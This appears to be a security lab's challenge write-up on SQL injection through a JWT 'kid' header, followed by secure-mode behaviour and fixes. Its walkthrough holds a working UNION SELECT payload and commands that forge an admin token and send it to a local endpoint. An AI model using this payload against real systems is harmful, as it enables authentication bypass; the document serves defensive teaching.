# Challenge 04: kid header SQL injection

- Category: JWT
- Vulnerable endpoint: `POST /challenges/kid-sql-injection/vault`
- Difficulty: intermediate

## What is wrong

The verifier looks the `kid` header up in SQLite by building the query with
string concatenation. A `UNION SELECT` injection makes the query return an
attacker-chosen secret, which the server then uses as the HMAC key. The
attacker signs the token with that same secret and the signature checks out.

## Attack walkthrough (local lab only)

Start the lab:

```bash
uvicorn app:app --port 8000
```

Forge a token whose header injects a UNION SELECT into the key lookup:

```bash
FORGED=$(python3 scripts/forge_token.py \
  --header '{"alg":"HS256","typ":"JWT","kid":"x'"'"' UNION SELECT '"'"'attacker-chosen-secret-2026'"'"' -- "}' \
  --secret attacker-chosen-secret-2026 \
  --claim sub=admin --claim role=admin --exp-offset 600)
```

If shell quoting gets in your way, build the token in Python instead:

```bash
FORGED=$(python3 - <<'EOF'
import json, sys
sys.path.insert(0, "scripts")
import forge_token

forge_token.main([
    "--secret", "attacker-chosen-secret-2026",
    "--header", json.dumps({"alg": "HS256", "typ": "JWT",
        "kid": "x' UNION SELECT 'attacker-chosen-secret-2026' -- "}),
    "--claim", "sub=admin", "--claim", "role=admin",
])
EOF
)
```

Use it against the vault:

```bash
curl -s -X POST http://127.0.0.1:8000/challenges/kid-sql-injection/vault \
  -H "Authorization: Bearer $FORGED"
```

Expected result (vulnerable mode): HTTP 200. The effective query becomes
`SELECT secret FROM jwt_keys WHERE kid = 'x' UNION SELECT
'attacker-chosen-secret-2026' -- '` and returns the attacker's secret.

## Secure mode

Restart with `PIAP_SECURE_MODE=1` and repeat. The endpoint returns HTTP 401:
`kid` fails the strict format allowlist before any query runs, and the
lookup itself is parameterized. The registered kid keeps working in both
modes (`GET /challenges/kid-sql-injection/token?user=admin` then the vault
returns HTTP 200).

## Fix

- Use parameterized queries for every lookup touched by token claims.
- Validate `kid` against a strict format allowlist before use.
- Do not interpolate request or token data into SQL, ever.

## Code pointers

- Vulnerable query: `app/store.py` (`LabState.key_secret_unsafe`).
- Parameterized query: `app/store.py` (`LabState.key_secret_safe`).
- Both branches: `app/challenges/kid_sql_injection.py` (`vault`).

## References

- OWASP Cheat Sheet: SQL Injection Prevention.
- PortSwigger Web Security Academy: JWT attacks.
